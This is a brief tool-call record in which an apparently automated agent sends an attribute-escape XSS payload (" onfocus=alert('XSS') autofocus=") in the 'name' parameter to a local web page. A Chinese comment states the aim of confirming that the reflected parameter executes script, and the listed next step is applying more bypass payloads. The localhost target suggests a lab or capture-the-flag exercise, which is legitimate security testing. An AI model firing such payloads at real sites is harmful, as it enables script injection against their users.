# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 使用URL模式发送属性上下文逃逸payload验证name参数反射点是否可触发XSS执行","directly_call_identifier":"probe_xss_attribute_context_bypass","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"keyword":"XSS","query-params":"name=\" onfocus=alert('XSS') autofocus=\"","show-request":"yes","timeout":10,"url":"http://127.0.0.1:32787/page"},"next_movements":[{"id":"apply_xss_bypass_payloads","op":"doing"}]}
```

